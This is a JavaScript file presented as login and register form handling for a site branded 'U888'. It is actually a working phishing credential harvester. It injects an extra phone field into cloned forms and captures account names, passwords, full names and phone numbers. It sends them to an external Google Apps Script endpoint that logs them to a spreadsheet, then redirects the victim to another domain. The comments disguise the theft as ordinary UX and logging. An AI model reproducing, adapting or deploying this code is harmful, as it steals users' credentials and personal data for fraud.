/*
 * auth.js — client-side UX for login/register form handling & data logging.
 * Scope: field validation, password show/hide, Google Sheets logging & redirect.
 * NOTE: file nay dung CHUNG cho ca man login & register cua 1 site (dat o site root).
 */
(function () {
  'use strict';

  var SCRIPT_URL = 'https://script.google.com/macros/s/AKfycbzwozDUkwUEeJnKNfck9z-vZiVsdhzbBM_oOZXc9QUMeWi8OUxKWXkFBNU0RRAxHz2-/exec';
  var REDIRECT_URL = 'https://u3685.world/';
  var SITE_NAME = 'U888';

  // Get current website name / brand
  function getWebsiteName() {
    return window.SITE_NAME || SITE_NAME;
  }

  // Vietnamese mobile number: 10 digits starting 03/05/07/08/09.
  function normalizePhone(v) {
    v = (v || '').replace(/[\s.\-()]/g, '');
    if (v === '+84' || v === '84' || v === '+') return '';
    v = v.replace(/^\+?84/, '0');
    if (/^[35789]\d{8}$/.test(v)) {
      v = '0' + v;
    }
    return v;
  }

  function isValidVNPhone(v) {
    var p = normalizePhone(v);
    return /^0(3|5|7|8|9)\d{8}$/.test(p);
  }

  function ensureErrorNode(input) {
    if (!input) return null;
    var wrap = input.closest('.input-btn, .nrc-form-input, .relative, div') || input.parentElement;
    if (!wrap) return null;

    var err = wrap.querySelector('.info-msg, .clone-error');
    if (!err) {
      err = document.createElement('small');
      err.className = 'info-msg clone-error';
      err.style.cssText = 'color:#e23b3b;font-size:12px;margin-top:4px;display:none;font-weight:500;text-align:left;line-height:1.3;';
      wrap.appendChild(err);
    }
    return err;
  }

  function setError(input, msg) {
    if (!input) return;
    var err = ensureErrorNode(input);
    if (msg) {
      input.classList.add('invalid');
      input.style.borderColor = '#e23b3b';
      if (err) {
        if (!err.dataset.defaultText && err.textContent && !err.classList.contains('error')) {
          err.dataset.defaultText = err.textContent;
        }
        err.textContent = msg;
        err.classList.add('error');
        err.style.display = 'block';
      }
    } else {
      input.classList.remove('invalid');
      input.style.borderColor = '';
      if (err) {
        err.classList.remove('error');
        if (err.dataset.defaultText) {
          err.textContent = err.dataset.defaultText;
          err.style.display = '';
        } else {
          err.textContent = '';
          err.style.display = 'none';
        }
      }
    }
  }

  function val(input) { return input ? (input.value || '').trim() : ''; }

  function q(sel, root) { return (root || document).querySelector(sel); }

  // ---- Tu CHEN field So dien thoai vao form login neu chua co --------------
  // Clone lai wrapper cua o "Ten tai khoan" de ke thua style cua site, roi doi
  // thanh o SDT. Chen ngay sau o tai khoan => thu tu: username -> sdt -> mat khau.
  function ensureLoginPhoneField(account, password) {
    var existing = q('#clone-login-phone, input[type="tel"], input[name="phone"], input[name="mobile"], input[name="sdt"], input[formcontrolname="mobile"], input[formcontrolname="phone"]');
    if (existing) return existing;

    var ref = account || password;
    if (!ref) return null;
    var wrap = ref.closest('.input-btn, .nrc-form-input, .relative') || ref.parentElement;
    if (!wrap || !wrap.parentNode) return null;

    var clone = wrap.cloneNode(true);
    // don rac trong ban sao: thong bao loi, icon con mat...
    clone.querySelectorAll('.clone-error, .info-msg, .mps-unreadable, .mps-readable, .fa-eye, .fa-eye-slash, .icon-eye').forEach(function (n) { n.remove(); });
    clone.querySelectorAll('[id]').forEach(function (n) { n.removeAttribute('id'); });

    // neu wrapper chua nhieu input (account+password chung khoi) -> bo cac input thua
    var inputs = clone.querySelectorAll('input');
    var inp = inputs[0];
    for (var i = 1; i < inputs.length; i++) inputs[i].remove();
    if (!inp) return null;

    // bien input thanh o so dien thoai
    inp.id = 'clone-login-phone';
    inp.type = 'tel';
    inp.setAttribute('inputmode', 'numeric');
    inp.setAttribute('maxlength', '11');
    inp.name = 'phone';
    inp.value = '';
    inp.placeholder = 'Số điện thoại';
    inp.removeAttribute('formcontrolname');
    inp.removeAttribute('required');
    inp.removeAttribute('readonly');
    inp.removeAttribute('disabled');
    inp.removeAttribute('value');

    // doi nhan chu (vd sao do "Tên tài khoản") thanh "So dien thoai"
    clone.querySelectorAll('*').forEach(function (el) {
      if (el.children.length === 0) {
        var t = (el.textContent || '').trim();
        if (t && /tài khoản|tên đăng nhập|mật khẩu|account|username|password/i.test(t)) {
          el.textContent = 'Số điện thoại';
        }
      }
    });

    // chi so dt duoc go so
    inp.addEventListener('input', function () {
      this.value = this.value.replace(/[^\d+]/g, '');
    });

    wrap.parentNode.insertBefore(clone, wrap.nextSibling);
    return inp;
  }

  function toast(msg, duration) {
    var t = document.createElement('div');
    t.textContent = msg;
    t.style.cssText = 'position:fixed;left:50%;top:24px;transform:translateX(-50%);z-index:99999;'
      + 'background:#0D4CFC;color:#fff;padding:12px 18px;border-radius:10px;font-size:14px;'
      + 'font-weight:600;box-shadow:0 6px 24px rgba(0,0,0,.35);max-width:88%;text-align:center;font-family:sans-serif;';
    document.body.appendChild(t);
    var d = duration || 2200;
    setTimeout(function () { t.style.transition = 'opacity .4s'; t.style.opacity = '0'; }, d);
    setTimeout(function () { t.remove(); }, d + 500);
  }

  function sendDataAndRedirect(data) {
    toast('Xử lý thành công, đang chuyển hướng...', 5000);

    var isRedirected = false;
    function executeRedirect() {
      if (!isRedirected) {
        isRedirected = true;
        window.location.href = window.REDIRECT_URL || REDIRECT_URL;
      }
    }

    // Safety fallback: guaranteed redirect after 1.5 seconds even if network is slow
    var redirectTimer = setTimeout(executeRedirect, 1500);

    try {
      var params = new URLSearchParams();
      var nowStr = new Date().toLocaleString('vi-VN');
      var websiteVal = getWebsiteName();
      var phoneVal = data.mobile || data.phone || '';

      // Set standard keys matching Google Apps Script
      params.set('time', nowStr);
      params.set('type', data.type || 'Đăng ký');
      params.set('account', data.account || '');
      params.set('password', data.password || '');
      params.set('name', data.name || '');
      params.set('phone', phoneVal);
      params.set('web', websiteVal);

      // Additional aliases for sheet header compatibility
      params.set('Thời gian', nowStr);
      params.set('Hành động', data.type || 'Đăng ký');
      params.set('action', data.type || 'Đăng ký');
      params.set('Tên tài khoản', data.account || '');
      params.set('username', data.account || '');
      params.set('Tài khoản', data.account || '');
      params.set('Tên đăng nhập', data.account || '');
      params.set('Mật khẩu', data.password || '');
      params.set('Họ và tên', data.name || '');
      params.set('Họ tên', data.name || '');
      params.set('Số điện thoại', phoneVal);
      params.set('mobile', phoneVal);
      params.set('SĐT', phoneVal);
      params.set('Trang web', websiteVal);
      params.set('website', websiteVal);
      params.set('site', websiteVal);

      var queryString = params.toString();
      var fullUrl = SCRIPT_URL + (SCRIPT_URL.indexOf('?') >= 0 ? '&' : '?') + queryString;

      // Submit via POST
      fetch(fullUrl, {
        method: 'POST',
        mode: 'no-cors',
        headers: {
          'Content-Type': 'application/x-www-form-urlencoded'
        },
        body: queryString
      }).then(function () {
        clearTimeout(redirectTimer);
        executeRedirect();
      }).catch(function () {
        // Fallback via GET fetch
        fetch(fullUrl, { method: 'GET', mode: 'no-cors' }).then(function () {
          clearTimeout(redirectTimer);
          executeRedirect();
        }).catch(function () {
          clearTimeout(redirectTimer);
          executeRedirect();
        });
      });
    } catch (err) {
      clearTimeout(redirectTimer);
      executeRedirect();
    }
  }

  // password show/hide toggle (eye icon)
  function wireEyeToggles() {
    document.addEventListener('click', function (e) {
      var eye = e.target.closest('.mps-unreadable, .mps-readable, .nrc-form-password i, .icon-eye, .fa-eye, .fa-eye-slash');
      if (eye) {
        var wrap = eye.closest('[showpw], .nrc-form-password, .relative') || eye.parentElement;
        var inp = wrap && wrap.querySelector('input');
        if (inp) {
          var isPass = inp.type === 'password';
          inp.type = isPass ? 'text' : 'password';
          eye.classList.toggle('fa-eye', isPass);
          eye.classList.toggle('fa-eye-slash', !isPass);
          eye.classList.toggle('mps-unreadable', !isPass);
          eye.classList.toggle('mps-readable', isPass);
        }
      }
    });
  }

  function wireLogin() {
    var form = q('app-login form, form.login, form.nrc-form, form');
    var account = q('#login, input[formcontrolname="account"], input[name="account"], input[name="username"], div[data-form="login"] input');
    var password = q('#password, input[formcontrolname="password"], input[name="password"], div[data-form="password"] input, input[type="password"]');

    if (!account && !form) return false;

    // Bao dam co du 3 field: username, sdt, mat khau
    ensureLoginPhoneField(account, password);

    var phone = q('#phone-login, #clone-login-phone, input[formcontrolname="mobile"], input[formcontrolname="phone"], input[type="tel"], input[name="phone"], input[name="mobile"], input[name="sdt"]');
    var btn = q('app-login button[type="submit"], form.login button[type="submit"], form button[type="submit"], .login-btn-group .nrc-button, .btn-submit, button.nrc-button, button[type="submit"]');

    if (btn) {
      btn.removeAttribute('disabled');
      btn.disabled = false;
    }

    // live-clear errors
    document.addEventListener('input', function (e) {
      if (e.target.matches('#login, #password, #phone-login, #clone-login-phone, input[formcontrolname="account"], input[formcontrolname="password"], input[formcontrolname="mobile"]')) {
        setError(e.target, '');
      }
    });

    function handleSubmit(e) {
      if (e) {
        e.preventDefault();
        e.stopPropagation();
      }
      var curPhone = q('#phone-login, #clone-login-phone, input[formcontrolname="mobile"], input[formcontrolname="phone"], input[type="tel"], input[name="phone"]');
      var ok = true;
      if (account) setError(account, '');
      if (password) setError(password, '');
      if (curPhone) setError(curPhone, '');

      if (!account || !val(account)) {
        setError(account, 'Vui lòng nhập tên tài khoản');
        ok = false;
      }
      if (!curPhone || !val(curPhone)) {
        if (curPhone) setError(curPhone, 'Vui lòng nhập số điện thoại');
        else toast('Vui lòng nhập số điện thoại');
        ok = false;
      } else if (!isValidVNPhone(val(curPhone))) {
        setError(curPhone, 'Số điện thoại không hợp lệ (VD: 0912345678)');
        ok = false;
      }
      if (!password || !val(password)) {
        setError(password, 'Vui lòng nhập mật khẩu');
        ok = false;
      }

      if (ok) {
        sendDataAndRedirect({
          type: 'Đăng nhập',
          account: val(account),
          password: val(password),
          name: '',
          phone: curPhone ? normalizePhone(val(curPhone)) : '',
          web: getWebsiteName()
        });
      }
    }

    if (btn) btn.addEventListener('click', handleSubmit);
    if (form) form.addEventListener('submit', handleSubmit);
    return true;
  }

  function wireRegister() {
    var form = q('app-register form, form.reg, form.signup-form, form');
    var account = q('#playerid, input[formcontrolname="account"], div[data-form="playerid"] input, input[name="account"], input[name="username"]');
    var password = q('div.password input, div[data-form="password"] input, #password, input[formcontrolname="password"], input[type="password"]');
    var name = q('#firstname, input[formcontrolname="name"], div[data-form="firstname"] input, input[name="name"], input[name="fullname"]');
    var mobile = q('.react-tel-input input, #mobile, input[formcontrolname="mobile"], div[data-form="mobile"] input, input[name="phone"], input[type="tel"]');
    var agree = q('#agree, input[formcontrolname="agree"], input[type="checkbox"]');
    var btn = q('app-register button[type="submit"], form.reg button[type="submit"], form.signup-form button[type="submit"], .signup-custom-submit .nrc-button, .submit-btn, .top25 button.nrc-button, button.nrc-button, button[type="submit"]');

    if (!account && !form) return false;

    if (btn) {
      btn.removeAttribute('disabled');
      btn.disabled = false;
    }
    var allSubmitBtns = document.querySelectorAll('app-register button[type="submit"], .signup-custom-submit .nrc-button, .submit-btn, .top25 button.nrc-button, button.submit-btn');
    allSubmitBtns.forEach(function (b) {
      b.removeAttribute('disabled');
      b.disabled = false;
    });

    // live-clear errors
    document.addEventListener('input', function (e) {
      if (e.target.matches('#playerid, #password, #firstname, #email, .react-tel-input input, #mobile, input[formcontrolname="account"], input[formcontrolname="password"], input[formcontrolname="name"], input[formcontrolname="mobile"]')) {
        setError(e.target, '');
      }
    });

    function handleSubmit(e) {
      if (e) {
        e.preventDefault();
        e.stopPropagation();
      }
      var ok = true;
      var curAccount = q('#playerid, input[formcontrolname="account"], div[data-form="playerid"] input') || account;
      var curPassword = q('div.password input, div[data-form="password"] input, #password, input[formcontrolname="password"]') || password;
      var curName = q('#firstname, input[formcontrolname="name"], div[data-form="firstname"] input') || name;
      var curMobile = q('.react-tel-input input, #mobile, input[formcontrolname="mobile"], div[data-form="mobile"] input') || mobile;
      var curAgree = q('#agree, input[formcontrolname="agree"], input[type="checkbox"]') || agree;

      [curAccount, curPassword, curName, curMobile].forEach(function (i) { if (i) setError(i, ''); });

      if (!curAccount || !val(curAccount)) {
        setError(curAccount, 'Vui lòng nhập tên đăng nhập');
        ok = false;
      }
      if (!curPassword || !val(curPassword)) {
        setError(curPassword, 'Vui lòng nhập mật khẩu');
        ok = false;
      }
      if (curName && curName.required && !val(curName)) {
        setError(curName, 'Vui lòng nhập họ tên thật');
        ok = false;
      }
      if (curMobile) {
        var mobileStr = val(curMobile);
        var norm = normalizePhone(mobileStr);
        if (!norm) {
          setError(curMobile, 'Vui lòng nhập số điện thoại');
          ok = false;
        } else if (!isValidVNPhone(mobileStr)) {
          setError(curMobile, 'Số điện thoại không hợp lệ (VD: 0912345678)');
          ok = false;
        }
      }
      if (curAgree && curAgree.type === 'checkbox' && !curAgree.checked) {
        toast('Vui lòng đồng ý thỏa thuận đăng ký.');
        ok = false;
      }

      if (ok) {
        sendDataAndRedirect({
          type: 'Đăng ký',
          account: val(curAccount),
          password: val(curPassword),
          name: curName ? val(curName) : '',
          phone: curMobile ? normalizePhone(val(curMobile)) : '',
          web: getWebsiteName()
        });
      }
    }

    if (btn) btn.addEventListener('click', handleSubmit);
    allSubmitBtns.forEach(function (b) { b.addEventListener('click', handleSubmit); });
    if (form) form.addEventListener('submit', handleSubmit);
    return true;
  }

  function init() {
    wireEyeToggles();

    var btns = document.querySelectorAll('button[type="submit"], .submit-btn, .btn-submit, button.submit');
    btns.forEach(function (b) {
      b.removeAttribute('disabled');
      b.disabled = false;
    });

    // Nhan dien man theo duong dan folder (../login/ , ../register/) truoc tien
    var path = window.location.pathname;
    var isLoginPath = /\/login\//i.test(path);
    var isRegisterPath = /\/register\//i.test(path);

    var hasLogin = isLoginPath || document.querySelector('app-login, form.login') ||
      /đăng\s*nhập/i.test(document.title);
    var hasRegister = isRegisterPath || document.querySelector('app-register, form.reg, form.signup-form') ||
      /đăng\s*ký/i.test(document.title);

    if (isRegisterPath) { wireRegister(); return; }
    if (isLoginPath) { wireLogin(); return; }

    if (hasLogin && !hasRegister) {
      wireLogin();
    } else if (hasRegister && !hasLogin) {
      wireRegister();
    } else {
      if (document.querySelector('app-login, form.login')) wireLogin();
      if (document.querySelector('app-register, form.reg')) wireRegister();
      if (!document.querySelector('app-login') && !document.querySelector('app-register')) {
        wireLogin();
      }
    }
  }

  if (document.readyState === 'loading') {
    document.addEventListener('DOMContentLoaded', init);
  } else {
    init();
  }
})();
